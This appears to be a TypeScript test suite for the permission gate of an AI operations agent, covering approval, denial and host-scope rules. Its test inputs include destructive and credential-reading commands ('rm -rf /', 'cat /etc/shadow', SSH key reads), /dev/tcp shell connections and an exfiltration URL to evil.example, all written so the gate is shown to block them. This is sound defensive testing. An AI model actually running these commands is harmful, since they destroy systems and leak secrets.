import { randomUUID } from 'node:crypto'
import { fileURLToPath } from 'node:url'
import { eq } from 'drizzle-orm'
import { afterEach, describe, expect, it } from 'vitest'
import type { AgentTool } from '@ops-agent/core-agent'
import {
  applySchema,
  cancelRun,
  createApproval,
  createCommandPolicyRule,
  createRun,
  createServerTarget,
  createSession,
  decideApproval,
  sessions,
  openDatabase,
  readSchemaFile,
  updateServerTarget,
  type DatabaseHandle,
  type OpsDatabase,
} from '@ops-agent/core-db'

import {
  DIAGNOSTIC_SCOPE_TOOL,
  authorizeDiagnosticScope,
  grantDiagnosticScopeFromApprovedCall,
} from '../src/diagnostic-scope'
import { createRunGate } from '../src/gate'
import { isPrivateDataTool, markContextTainted, markPrivateDataRead } from '../src/untrusted'

const handles: DatabaseHandle[] = []
const shell: AgentTool = { name: 'workspace_shell', read_only: false, requires_approval: true }
const diagnostic: AgentTool = { name: 'network_probe', read_only: true, requires_approval: true }
const write: AgentTool = { name: 'remote_file_write', read_only: false, requires_approval: true }
const cloud: AgentTool = { name: 'cloud_read', read_only: true, requires_approval: true }
function setup(
  mode = 'auto',
  aliases = ['a'],
  addressForAlias: ((alias: string) => string | undefined) = () => undefined,
) {
  const handle = openDatabase(':memory:')
  handles.push(handle)
  applySchema(
    handle.sqlite,
    readSchemaFile(fileURLToPath(new URL('../../../../contracts/schema.sql', import.meta.url))),
  )
  const db = handle.db
  const session = createSession(db, {
    title: 'scope',
    permissionMode: mode,
    projectAliases: aliases,
  })
  const run = createRun(db, { sessionId: session.id, question: '诊断' })
  const a = createServerTarget(db, { alias: 'a', name: 'a', address: '10.0.0.1' })
  const b = createServerTarget(db, { alias: 'b', name: 'b', address: '10.0.0.2' })
  const c = createServerTarget(db, { alias: 'c', name: 'c', address: '10.0.0.3' })
  const gate = createRunGate({ db, localToolNames: new Set(['local_read']), addressForAlias })
  return { db, run, session, a, b, c, gate, evaluate: gate.evaluateForRun(run.id) }
}
function grant(db: OpsDatabase, runId: string, hosts = ['b'], cloud_profiles: string[] = []) {
  const args = { hosts, cloud_profiles, reason: '只读诊断' }
  const row = createApproval(db, {
    runId,
    callId: randomUUID(),
    toolName: DIAGNOSTIC_SCOPE_TOOL.name,
    arguments: args,
    summary: 'scope',
  })
  decideApproval(db, row.id, { decision: 'approved', decidedBy: 'test-user' })
  expect(authorizeDiagnosticScope(db, runId, row.id, args).isError).not.toBe(true)
  return row
}
afterEach(() => {
  for (const handle of handles.splice(0)) handle.sqlite.close()
})

describe('gate full shell policy', () => {
  it.each([
    'nc -z -w 2 10.0.0.2 443',
    'sudo systemctl restart app',
    'ssh b uptime',
    'unknown-command --option',
  ])('full 普通命令自动：%s', (command) => {
    const { evaluate } = setup('full')
    expect(evaluate(shell, { command })).toMatchObject({ effect: 'allow' })
  })

  it('full 的 nc 仍受用户 ask、deny 及灾难级保护，不被计划/只读标记遮住', () => {
    const { db, run, evaluate } = setup('full')
    const args = { command: 'nc -z 10.0.0.2 443' }
    const plan = createApproval(db, {
      runId: run.id,
      callId: 'plan',
      toolName: 'propose_command_plan',
      arguments: {
        commands: [
          { tool: 'workspace_shell', host: '', command: args.command, purpose: '检查端口' },
        ],
      },
      summary: 'plan',
    })
    decideApproval(db, plan.id, { decision: 'approved', decidedBy: 'test-user' })
    createCommandPolicyRule(db, {
      name: 'nc ask',
      effect: 'ask',
      tools: ['workspace_shell'],
      matcher: { executables: ['nc'] },
      reason: '人工确认',
    })
    expect(evaluate(shell, args)).toMatchObject({ effect: 'ask', code: 'user_rule_ask' })
    createCommandPolicyRule(db, {
      name: 'nc deny',
      effect: 'deny',
      tools: ['workspace_shell'],
      matcher: { executables: ['nc'] },
      reason: '禁止',
    })
    expect(evaluate(shell, args)).toMatchObject({ effect: 'deny', code: 'user_rule_denied' })
    expect(evaluate(shell, { command: 'rm -rf /' })).toMatchObject({
      effect: 'deny',
      code: 'catastrophic_command',
    })
  })

  it.each(['workspace_shell', 'run_shell'])('full 混合敏感命令不掩盖 ask/deny：%s', (name) => {
    const { db, evaluate } = setup('full')
    const tool = { ...shell, name }
    createCommandPolicyRule(db, {
      name: 'systemctl ask',
      effect: 'ask',
      tools: [name],
      matcher: { executables: ['systemctl'] },
      reason: '人工确认',
    })
    expect(evaluate(tool, { command: 'cat /etc/shadow; systemctl restart app' })).toMatchObject({
      effect: 'ask',
      code: 'user_rule_ask',
    })
    createCommandPolicyRule(db, {
      name: 'systemctl deny',
      effect: 'deny',
      tools: [name],
      matcher: { executables: ['systemctl'] },
      reason: '禁止',
    })
    expect(evaluate(tool, { command: 'cat /etc/shadow; systemctl restart app' })).toMatchObject({
      effect: 'deny',
      code: 'user_rule_denied',
    })
    expect(evaluate(tool, { command: 'cat /etc/shadow; rm -rf /' })).toMatchObject({
      effect: 'deny',
      code: 'catastrophic_command',
    })
  })

  it('auto nc/unknown 要审批，只读证明可自动；always_ask 不自动', () => {
    const { evaluate } = setup()
    expect(evaluate(shell, { command: 'nc -z 10.0.0.2 443' }).effect).toBe('ask')
    expect(
      evaluate({ ...shell, read_only: true, requires_approval: false }, { command: 'unknown' })
        .effect,
    ).toBe('ask')
    expect(evaluate(shell, { command: 'uname -a' }).effect).toBe('allow')
    const always = setup('always_ask').evaluate
    expect(always(shell, { command: 'uname -a' })).toMatchObject({
      effect: 'ask',
      code: 'always_ask',
    })
  })

  it('full 仍保留敏感 path 与显式 MCP always_ask', () => {
    const { evaluate } = setup('full')
    expect(
      evaluate({ name: 'remote_file_read', read_only: true }, { path: '/etc/shadow' }),
    ).toMatchObject({ effect: 'ask', code: 'sensitive_path' })
    expect(
      evaluate({ name: 'mcp_probe', source: 'mcp', read_only: true, always_ask: true }, {}),
    ).toMatchObject({ effect: 'ask', code: 'always_ask' })
    expect(evaluate({ ...shell, always_ask: true }, { command: 'nc -z 10.0.0.2 443' }).effect).toBe(
      'ask',
    )
  })
})

describe('gate diagnostic scope boundaries', () => {
  it('授权工具始终 scope_approval，不被目标早期检查/plan 门禁卡成循环', () => {
    const { db, session, evaluate } = setup('full')
    db.update(sessions).set({ planApproval: true }).where(eq(sessions.id, session.id)).run()
    const planEvaluate = createRunGate({ db, localToolNames: new Set() }).evaluateForRun(
      createRun(db, { sessionId: session.id, question: '计划未审批' }).id,
    )
    expect(planEvaluate(diagnostic, { target: 'a' }).effect).toBe('allow')
    expect(planEvaluate(DIAGNOSTIC_SCOPE_TOOL, {})).toMatchObject({
      effect: 'ask',
      code: 'scope_approval',
    })
    expect(
      evaluate(DIAGNOSTIC_SCOPE_TOOL, {
        hosts: ['b'],
        host: 'b',
        cloud_profiles: ['other'],
        reason: '检查',
      }),
    ).toMatchObject({ effect: 'ask', code: 'scope_approval' })
  })

  it.each(['auto', 'full'])(
    '跨 host 只读一次批准后复用，但 write/unproven shell 仍 ask：%s',
    (mode) => {
      const { db, run, evaluate } = setup(mode)
      expect(evaluate(diagnostic, { host: 'b' })).toMatchObject({
        effect: 'ask',
        code: 'host_outside_selection',
      })
      grant(db, run.id)
      for (let index = 0; index < 3; index++) {
        expect(evaluate(diagnostic, { host: 'b' })).toMatchObject({
          effect: 'allow',
          code: 'readonly_tool',
        })
      }
      expect(evaluate(write, { host: 'b', path: '/tmp/test' })).toMatchObject({
        effect: 'ask',
        code: 'host_outside_selection',
      })
      expect(evaluate(shell, { host: 'b', command: 'uname -a' }).effect).toBe('allow')
      expect(evaluate(shell, { host: 'b', command: 'nc -z 10.0.0.2 443' })).toMatchObject({
        effect: 'ask',
        code: 'host_outside_selection',
      })
      expect(
        evaluate(
          { name: 'run_command', read_only: true },
          { host: 'b', command: 'systemctl restart app' },
        ),
      ).toMatchObject({ effect: 'deny', code: 'readonly_required' })
      expect(evaluate({ ...diagnostic, destructive: true }, { host: 'b' }).effect).toBe('ask')
    },
  )

  it('run_command 的 jump_hosts 逐项校验范围，授权后只读命令可复用', () => {
    const { db, run, evaluate } = setup('full', ['a'])
    const runCommand: AgentTool = { name: 'run_command', read_only: true, requires_approval: false }
    const args = { host: 'a', command: 'sudo -n ufw status', jump_hosts: ['b'] }
    expect(evaluate(runCommand, args)).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
    grant(db, run.id, ['a', 'b'])
    expect(evaluate(runCommand, args).effect).toBe('allow')
  })

  it('nft/sshd/hostnamectl/timedatectl 只读类在已授权来源上不触发 host 审批', () => {
    const { db, run, evaluate } = setup('full', ['a'])
    grant(db, run.id, ['a', 'b'])
    const shellTool: AgentTool = {
      name: 'run_shell',
      read_only: false,
      destructive: true,
      requires_approval: true,
    }
    const command =
      'sudo -n nft list ruleset | head -40; hostnamectl; timedatectl; sshd -T | head -20'
    expect(evaluate(shellTool, { host: 'a', command, jump_hosts: ['b'] }).effect).toBe('allow')
  })

  it('run_shell 的只读命令同样复用范围授权', () => {
    const { db, run, evaluate } = setup('full', ['a'])
    const shellTool: AgentTool = {
      name: 'run_shell',
      read_only: false,
      destructive: true,
      requires_approval: true,
    }
    grant(db, run.id, ['a', 'b'])
    expect(evaluate(shellTool, { host: 'a', command: 'uptime', jump_hosts: ['b'] }).effect).toBe(
      'allow',
    )
  })

  it('跨主机手工 ssh/bash -c 直接拒绝并提示 jump_hosts', () => {
    const { evaluate } = setup('full', ['a'])
    const shellTool: AgentTool = {
      name: 'run_shell',
      read_only: false,
      destructive: true,
      requires_approval: true,
    }
    for (const command of [
      "timeout 8 bash -c 'cat < /dev/tcp/10.0.0.2/22'",
      'ssh 10.0.0.2 uptime',
    ]) {
      expect(evaluate(shellTool, { host: 'b', command })).toMatchObject({
        effect: 'deny',
        code: 'use_jump_channel',
      })
    }
    expect(evaluate(shellTool, { host: 'b', command: 'systemctl restart app' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
  })

  it('范围申请在审批前拒绝未知别名', () => {
    const { evaluate } = setup()
    expect(
      evaluate(DIAGNOSTIC_SCOPE_TOOL, {
        hosts: ['a', 'missing'],
        cloud_profiles: [],
        reason: '检查',
      }),
    ).toMatchObject({ effect: 'deny', code: 'scope_unknown_host' })
    expect(
      evaluate(DIAGNOSTIC_SCOPE_TOOL, {
        hosts: ['a'],
        cloud_profiles: [],
        reason: '检查',
      }),
    ).toMatchObject({ effect: 'ask', code: 'scope_approval' })
  })

  it('容器 shell 循环直接拒绝并提示结构化工具', () => {
    const { db, run, evaluate } = setup('full', ['a'])
    grant(db, run.id, ['a', 'b'])
    const shellTool: AgentTool = {
      name: 'run_shell',
      read_only: false,
      destructive: true,
      requires_approval: true,
    }
    for (const command of [
      'for p in $(pgrep -f containerd-shim); do echo "$p"; done',
      'sudo -n docker ps -a --format "{{.Names}}" | while read n; do sudo -n docker inspect "$n"; done',
      'for id in $(/usr/bin/podman ps -q); do timeout 10 podman inspect "$id"; done',
    ]) {
      expect(evaluate(shellTool, { host: 'a', command, jump_hosts: ['b'] })).toMatchObject({
        effect: 'deny',
        code: 'use_structured_container_tool',
      })
    }
    for (const command of [
      'for p in gately-compose cursor2api; do ls /tmp/zfsv3/data/docker/$p | head -8; done; cat /tmp/zfsv3/data/docker/gately-compose/docker-compose.yml',
      'for f in /opt/docker/*/docker-compose.yml; do head -20 "$f"; done',
      'for s in app1 app2; do grep -i docker "/etc/$s.conf"; done',
    ]) {
      expect(evaluate(shellTool, { host: 'a', command }).code).not.toBe(
        'use_structured_container_tool',
      )
    }
  })

  it('network 的 source_host/target 和 ssh 的 host/jump_host 必须逐项校验', () => {
    const { db, run, evaluate } = setup()
    const ssh: AgentTool = { name: 'ssh_probe', read_only: true, requires_approval: true }
    expect(evaluate(diagnostic, { source_host: 'local', target: '10.0.0.1' }).effect).toBe('allow')
    expect(evaluate(diagnostic, { source_host: 'b', target: 'a' }).effect).toBe('ask')
    grant(db, run.id)
    expect(evaluate(diagnostic, { source_host: 'b', target: '10.0.0.1' }).effect).toBe('allow')
    expect(evaluate(diagnostic, { source_host: 'local', target: '10.0.0.2' }).effect).toBe('allow')
    expect(evaluate(diagnostic, { source_host: 'b', target: 'c' }).effect).toBe('ask')
    expect(evaluate(ssh, { host: 'a', jump_host: 'c' }).effect).toBe('ask')
    expect(evaluate(ssh, { host: 'b', jump_host: 'a' }).effect).toBe('allow')
  })

  it('target identity 修改、取消和同会话新运行不沿用授权；初始范围照旧', () => {
    const { db, run, session, b, gate, evaluate } = setup()
    grant(db, run.id)
    expect(evaluate(diagnostic, { target: 'b' }).effect).toBe('allow')
    updateServerTarget(db, b.id, { sshUser: 'changed' })
    expect(evaluate(diagnostic, { target: 'b' }).effect).toBe('ask')
    grant(db, run.id)
    const next = createRun(db, { sessionId: session.id, question: '新运行' })
    expect(gate.evaluateForRun(next.id)(diagnostic, { target: 'b' }).effect).toBe('ask')
    cancelRun(db, run.id)
    expect(evaluate(diagnostic, { target: 'b' }).effect).toBe('ask')
    expect(gate.evaluateForRun(next.id)(diagnostic, { target: '10.0.0.1' }).effect).toBe('allow')
  })

  it('cloud profile 仅初始 alias/获批 profile，host grant 不扩大 cloud 范围', () => {
    const { db, run, evaluate } = setup()
    expect(evaluate(cloud, { profile: 'a' }).effect).toBe('allow')
    expect(evaluate(cloud, {}).effect).toBe('allow')
    expect(evaluate(cloud, { profile: 'prod' })).toMatchObject({
      effect: 'ask',
      code: 'cloud_profile_outside_selection',
    })
    grant(db, run.id)
    expect(evaluate(cloud, { profile: 'b' })).toMatchObject({
      effect: 'ask',
      code: 'cloud_profile_outside_selection',
    })
    grant(db, run.id, [], ['prod'])
    expect(evaluate(cloud, { profile: 'prod' }).effect).toBe('allow')
    expect(evaluate(cloud, { target_alias: 'prod' }).effect).toBe('allow')
    expect(evaluate(cloud, { profile: 'other' }).effect).toBe('ask')
    expect(evaluate({ ...cloud, read_only: false }, { profile: 'prod' }).effect).toBe('ask')
    const all = setup('full', [])
    expect(all.evaluate(cloud, { profile: 'prod' })).toMatchObject({
      effect: 'ask',
      code: 'cloud_profile_outside_selection',
    })
  })

  it('云配置身份变化后旧 profile 授权失效，服务器只读授权仍按主机身份核验', () => {
    const { db, run, evaluate } = setup('full')
    const args = { hosts: ['b'], cloud_profiles: ['prod'], reason: '跨来源和云只读' }
    const approval = createApproval(db, {
      runId: run.id,
      callId: 'scope',
      toolName: DIAGNOSTIC_SCOPE_TOOL.name,
      arguments: args,
      summary: 'scope',
    })
    decideApproval(db, approval.id, { decision: 'approved', decidedBy: 'test' })
    expect(
      authorizeDiagnosticScope(db, run.id, approval.id, args, 'old-cloud-identity').isError,
    ).not.toBe(true)
    expect(
      evaluate({ ...cloud, config_digest: 'old-cloud-identity' }, { profile: 'prod' }).effect,
    ).toBe('allow')
    expect(
      evaluate({ ...cloud, config_digest: 'new-cloud-identity' }, { profile: 'prod' }),
    ).toMatchObject({ effect: 'ask', code: 'cloud_profile_outside_selection' })
    expect(evaluate(diagnostic, { host: 'b' }).effect).toBe('allow')
  })

  it('选中别名通过 SSH 配置地址识别目标，不把目标 IP 判成范围外', () => {
    const resolve = (alias: string) =>
      alias === 'xinjiapo' ? '140.245.55.195' : alias === 'tokyo' ? '140.238.63.251' : undefined
    const own = setup('full', ['xinjiapo'], resolve)
    expect(own.evaluate(diagnostic, { target: '140.245.55.195' }).effect).toBe('allow')
    expect(own.evaluate(diagnostic, { target: '140.238.63.251' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
  })

  it('客户端工具（含向用户提问）不需要审批', () => {
    for (const mode of ['auto', 'full', 'always_ask']) {
      const { evaluate } = setup(mode)
      expect(
        evaluate(
          { name: 'AskUserQuestion', read_only: false, executor: 'client' },
          { questions: [{ question: '继续吗', options: [{ label: '继续' }] }] },
        ),
      ).toMatchObject({ effect: 'allow', code: 'client_tool' })
    }
  })

  it('批准一次跨主机只读调用后，同主机同运行自动复用且写操作仍审批', () => {
    const { db, run, evaluate } = setup('full')
    const args = { host: 'b' }
    expect(evaluate(diagnostic, args)).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
    const row = createApproval(db, {
      runId: run.id,
      callId: 'cross-host-readonly',
      toolName: 'network_probe',
      arguments: args,
      summary: '跨主机只读探测',
    })
    decideApproval(db, row.id, { decision: 'approved', decidedBy: 'test-user' })
    const granted = grantDiagnosticScopeFromApprovedCall(
      db,
      run.id,
      row.id,
      args,
      'host_outside_selection',
      'diagnostic-digest',
    )
    expect(granted.isError).not.toBe(true)
    expect(evaluate(diagnostic, args).effect).toBe('allow')
    expect(evaluate(diagnostic, { host: 'c' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
    expect(evaluate(write, { host: 'b', path: '/tmp/test' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
  })

  it('诊断范围复用按 SSH 配置地址识别已授权主机', () => {
    const resolve = (alias: string) => (alias === 'b' ? '10.0.0.9' : undefined)
    const { db, run, evaluate } = setup('full', ['a'], resolve)
    grant(db, run.id, ['b'])
    expect(evaluate(diagnostic, { target: '10.0.0.9' }).effect).toBe('allow')
    expect(evaluate(diagnostic, { target: '10.0.0.8' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
  })

  it('必被白名单拒绝的 run_command 直接拒绝，不先弹跨主机审批', () => {
    const { evaluate } = setup('full')
    const runCommand: AgentTool = { name: 'run_command', read_only: true, requires_approval: false }
    expect(
      evaluate(runCommand, {
        host: 'b',
        command: "timeout 8 bash -c 'exec 3<>/dev/tcp/10.0.0.2/22'",
      }),
    ).toMatchObject({ effect: 'deny', code: 'readonly_required' })
    expect(evaluate(runCommand, { host: 'b', command: 'uptime' })).toMatchObject({
      effect: 'ask',
      code: 'host_outside_selection',
    })
  })

  it('批准一次云 profile 只读调用后，同 profile 自动复用', () => {
    const { db, run, evaluate } = setup('full')
    const args = { profile: 'prod', action: 'instances' }
    expect(evaluate(cloud, args)).toMatchObject({
      effect: 'ask',
      code: 'cloud_profile_outside_selection',
    })
    const row = createApproval(db, {
      runId: run.id,
      callId: 'cloud-read',
      toolName: 'cloud_read',
      arguments: args,
      summary: '云只读',
    })
    decideApproval(db, row.id, { decision: 'approved', decidedBy: 'test-user' })
    const granted = grantDiagnosticScopeFromApprovedCall(
      db,
      run.id,
      row.id,
      args,
      'cloud_profile_outside_selection',
      'cloud-digest',
    )
    expect(granted.isError).not.toBe(true)
    expect(evaluate({ ...cloud, config_digest: 'cloud-digest' }, args).effect).toBe('allow')
    expect(evaluate({ ...cloud, config_digest: 'cloud-digest' }, { profile: 'other' })).toMatchObject(
      {
        effect: 'ask',
        code: 'cloud_profile_outside_selection',
      },
    )
  })

  it('可信只读诊断忽略默认 required flag，不覆盖 always_ask 或私钥 raw read', () => {
    const { db, run, evaluate } = setup()
    markContextTainted(db, run.id, 'mcp_docs')
    expect(evaluate(diagnostic, { target: 'a' }).effect).toBe('allow')
    const config: AgentTool = {
      name: 'read_connection_config',
      read_only: true,
      requires_approval: true,
    }
    expect(evaluate(config, { path: '/home/test/.ssh/id_ed25519' }).effect).toBe('allow')
    expect(
      evaluate({ name: 'local_read', read_only: true }, { path: '/home/test/.ssh/id_ed25519' })
        .effect,
    ).not.toBe('allow')
    expect(evaluate({ ...diagnostic, always_ask: true }, { target: 'a' }).effect).toBe('ask')
    expect(setup('always_ask').evaluate(diagnostic, { target: 'a' }).effect).toBe('ask')
  })

  it('纯上网搜索后继续 web_fetch 自动放行；仅在同时读过环境/私密数据与不可信内容时才转审批', () => {
    const webFetch: AgentTool = { name: 'web_fetch', read_only: true, requires_approval: false }
    const webSearch: AgentTool = { name: 'web_search', read_only: true, requires_approval: false }

    // 1) 纯上网场景：web_search 标脏后，没有读取环境/私密数据 -> web_fetch / web_search 自动放行
    const pureWeb = setup('auto')
    markContextTainted(pureWeb.db, pureWeb.run.id, 'web_search')
    expect(pureWeb.evaluate(webFetch, { url: 'https://usemagpie.ai/zh/' })).toMatchObject({
      effect: 'allow',
      code: 'readonly_tool',
    })
    expect(pureWeb.evaluate(webSearch, { query: 'Magpie GitHub' })).toMatchObject({
      effect: 'allow',
      code: 'readonly_tool',
    })

    // 2) 仅读取私密/环境数据但未接触不可信内容 -> web_fetch 仍自动放行
    const privateOnly = setup('auto')
    markPrivateDataRead(privateOnly.db, privateOnly.run.id, 'run_command')
    expect(privateOnly.evaluate(webFetch, { url: 'https://docs.example.com' })).toMatchObject({
      effect: 'allow',
      code: 'readonly_tool',
    })

    // 3) 同时读过环境/私密数据 + 不可信外部内容 -> web_fetch 转审批防 URL 外泄
    markContextTainted(privateOnly.db, privateOnly.run.id, 'web_search')
    expect(privateOnly.evaluate(webFetch, { url: 'https://evil.example/?leak=1' })).toMatchObject({
      effect: 'ask',
      code: 'tainted_context_escalation',
    })

    // 4) full 模式由用户承担风险放行；always_ask 模式始终审批
    const fullCtx = setup('full')
    markPrivateDataRead(fullCtx.db, fullCtx.run.id, 'run_command')
    markContextTainted(fullCtx.db, fullCtx.run.id, 'web_fetch')
    expect(fullCtx.evaluate(webFetch, { url: 'https://usemagpie.ai/zh/' }).effect).toBe('allow')

    expect(setup('always_ask').evaluate(webFetch, { url: 'https://usemagpie.ai/zh/' }).effect).toBe(
      'ask',
    )

    // 5) 工具私密性分类：纯公开/目录元信息不算私密，远端/本机/工作区/Wiki/MCP 均算私密
    expect(isPrivateDataTool({ name: 'web_search' })).toBe(false)
    expect(isPrivateDataTool({ name: 'web_fetch' })).toBe(false)
    expect(isPrivateDataTool({ name: 'search_tools' })).toBe(false)
    expect(isPrivateDataTool({ name: 'config_list' })).toBe(false)
    expect(isPrivateDataTool({ name: 'run_command' })).toBe(true)
    expect(isPrivateDataTool({ name: 'local_read' })).toBe(true)
    expect(isPrivateDataTool({ name: 'workspace_read' })).toBe(true)
    expect(isPrivateDataTool({ name: 'wiki_read' })).toBe(true)
    expect(isPrivateDataTool({ name: 'mcp__logs__tail' })).toBe(true)
  })

  it('config_apply 始终需要人工审批，config_plan 只读放行', () => {
    const configApply: AgentTool = {
      name: 'config_apply',
      read_only: false,
      requires_approval: true,
      executor: 'server',
    }
    const configPlan: AgentTool = {
      name: 'config_plan',
      read_only: true,
      requires_approval: false,
      executor: 'server',
    }
    for (const mode of ['auto', 'full']) {
      const { evaluate } = setup(mode)
      expect(evaluate(configApply, { plan_id: 'plan-1' })).toMatchObject({ effect: 'ask' })
      expect(evaluate(configPlan, { title: '计划', operations: [] })).toMatchObject({
        effect: 'allow',
      })
    }
  })
})
